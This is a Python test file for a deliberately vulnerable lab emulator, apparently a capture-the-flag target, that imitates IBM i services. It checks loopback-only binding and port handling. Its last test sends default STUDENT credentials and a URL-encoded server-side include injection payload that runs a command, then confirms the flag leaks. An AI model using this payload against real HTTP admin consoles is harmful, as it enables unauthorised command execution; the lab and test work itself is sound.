"""The services listener: off unless asked for, loopback only, and real HTTP over a real socket."""

import asyncio
import socket
from base64 import b64encode

import pytest

from silverlake import flags
from silverlake.config import ConfigError
from silverlake.net import services
from silverlake.system import profiles
from netutil import all_ports, free_port


def test_services_are_off_unless_asked_for():
    assert not services.wanted({}) and not services.wanted({"SILVERLAKE_SERVICES": "0"})
    assert services.wanted({"SILVERLAKE_SERVICES": "1"})


def test_ports_default_to_the_real_ones_and_can_move():
    assert services.ports({}) == {"httpadmin": 2001, "ftp": 2121, "mapper": 4449, "signon": 8476, "myapp": 9080,
                                  "tls5250": 5992, "httpadmin_tls": 2010, "ftp_tls": 2990, "signon_tls": 9476, "ssh": 2222}
    assert services.ports({"SILVERLAKE_HTTPADMIN_PORT": "2999"})["httpadmin"] == 2999
    with pytest.raises(ValueError, match="same port"):
        services.ports({"SILVERLAKE_HTTPADMIN_PORT": "2121"})
    with pytest.raises(ValueError):
        services.ports({"SILVERLAKE_HTTPADMIN_PORT": "70000"})


# -- auto-port: move a service off a taken port instead of failing to bind it ---------------------------

def test_resolve_ports_leaves_things_alone_when_auto_port_is_off():
    chosen = {"httpadmin": 2001, "ftp": 2121}
    assert services.resolve_ports("127.0.0.1", chosen, auto_port=False) == chosen


def test_resolve_ports_walks_a_taken_port_and_keeps_two_services_apart():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        s.listen()
        taken = s.getsockname()[1]
        out = services.resolve_ports("127.0.0.1", {"a": taken, "b": taken}, auto_port=True)
    assert out["a"] != taken and out["b"] != taken
    assert out["a"] != out["b"]            # walked past each other too, not just past `taken`


def test_resolve_ports_avoids_a_reserved_port_too():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    out = services.resolve_ports("127.0.0.1", {"a": port}, auto_port=True, reserved=frozenset({port}))
    assert out["a"] != port


def test_start_fails_on_a_taken_port_without_auto_port():
    store = profiles.load()
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        s.listen()
        env = all_ports(httpadmin=s.getsockname()[1])

        async def go():
            await services.start("127.0.0.1", lambda: store, env)
        with pytest.raises(OSError):
            asyncio.run(go())


def test_start_moves_off_a_taken_port_with_auto_port():
    store = profiles.load()
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        s.listen()
        env = all_ports(httpadmin=s.getsockname()[1])
        env["SILVERLAKE_AUTO_PORT"] = "1"

        async def go():
            servers = await services.start("127.0.0.1", lambda: store, env)
            for srv in servers:
                srv.close()
        asyncio.run(go())      # does not raise: moved to a free port instead


def test_services_refuse_to_bind_beyond_loopback():
    with pytest.raises(ConfigError):
        asyncio.run(services.start("0.0.0.0", lambda: None, {}))


def request(port, raw: bytes) -> bytes:
    with socket.create_connection(("127.0.0.1", port), timeout=3) as s:
        s.sendall(raw)
        out = b""
        while chunk := s.recv(4096):
            out += chunk
    return out


def test_the_console_answers_over_a_real_socket_and_the_exploit_works_end_to_end():
    store = profiles.load()
    port = free_port()
    cred = b64encode(b"STUDENT:STUDENT").decode()
    body = "name=ZZTEST&description=%3C%21--%23exec+cmd%3D%22DSPMSG+MSGQ%28QTMHHTTP%29%22+--%3E"

    async def go():
        servers = await services.start("127.0.0.1", lambda: store, all_ports(httpadmin=port))
        loop = asyncio.get_running_loop()
        try:
            call = lambda raw: loop.run_in_executor(None, request, port, raw)
            anon = await call(b"GET /HTTPAdmin HTTP/1.0\r\n\r\n")
            post = await call((f"POST /HTTPAdmin/servers HTTP/1.0\r\nAuthorization: Basic {cred}\r\n"
                               f"Content-Length: {len(body)}\r\n\r\n{body}").encode())
            page = await call(f"GET /HTTPAdmin/servers HTTP/1.0\r\nAuthorization: Basic {cred}\r\n\r\n".encode())
            big = await call((f"POST /HTTPAdmin/servers HTTP/1.0\r\nAuthorization: Basic {cred}\r\n"
                              "Content-Length: 999999\r\n\r\n").encode())
            junk = await call(b"nonsense\r\n\r\n")
            return anon, post, page, big, junk
        finally:
            for s in servers:
                s.close()

    anon, post, page, big, junk = asyncio.run(go())
    assert anon.startswith(b"HTTP/1.0 401") and b"WWW-Authenticate: Basic" in anon
    assert post.startswith(b"HTTP/1.0 302") and b"Location: /HTTPAdmin/servers" in post
    assert page.startswith(b"HTTP/1.0 200") and flags.flag("httpadmin-ssi-injection").encode() in page
    assert big.startswith(b"HTTP/1.0 413")
    assert junk.startswith(b"HTTP/1.0 400")
